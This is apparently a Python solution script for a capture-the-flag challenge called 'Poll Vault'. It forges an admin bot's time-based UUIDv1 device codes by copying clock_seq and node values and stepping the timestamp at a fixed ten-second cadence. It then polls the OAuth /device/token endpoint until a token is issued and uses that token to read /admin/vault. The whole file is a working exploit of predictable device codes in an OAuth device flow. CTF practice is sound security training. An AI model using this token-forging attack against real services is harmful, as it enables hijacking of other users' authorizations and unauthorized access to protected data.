#!/usr/bin/env python3
"""Poll Vault: forge the admin bot's UUIDv1 device_code (fixed cadence, ms-clock) and poll /device/token."""
import json, time, uuid, urllib.request, urllib.error

H = "https://pollvault.ctf.schlisa.org"
OFF = 0x01b21dd213814000          # 1582-10-15 -> 1970 in 100ns ticks
CS, NODE = 0x10c2, 0x118f588ea854  # clock_seq / node copied from our own device_code
PERIOD = 10                         # bot cadence (s), codes created at exact multiples


def call(method, path, body=None, headers=None):
    req = urllib.request.Request(H + path, method=method, headers=headers or {},
                                 data=json.dumps(body).encode() if body is not None else None)
    if body is not None:
        req.add_header("content-type", "application/json")
    try:
        with urllib.request.urlopen(req, timeout=15) as r:
            return r.status, json.loads(r.read())
    except urllib.error.HTTPError as e:
        return e.code, json.loads(e.read())


def forge(sec):
    t = sec * 10**7 + OFF
    return str(uuid.UUID(fields=(t & 0xffffffff, (t >> 32) & 0xffff, ((t >> 48) & 0x0fff) | 0x1000,
                                 ((CS >> 8) & 0x3f) | 0x80, CS & 0xff, NODE)))


# sanity: learn clock_seq/node from a live device_code
s, mine = call("POST", "/device/code")
u = uuid.UUID(mine["device_code"])
assert (u.clock_seq, u.node) == (CS, NODE), "clock_seq/node changed"

base = int(time.time()) // PERIOD * PERIOD
for sec in range(base - 3 * PERIOD, base - 280, -PERIOD):   # approved bot codes of the last ~5 min
    time.sleep(1.1)
    st, r = call("POST", "/device/token", {"grant_type": "urn:ietf:params:oauth:grant-type:device_code",
                                           "device_code": forge(sec)})
    print(sec, st, r)
    if "access_token" in r:
        time.sleep(1.1)
        st, v = call("GET", "/admin/vault", headers={"Authorization": "Bearer " + r["access_token"]})
        print(st, v)
        if st == 200 and "flag" in v:
            print(v["flag"])
            break
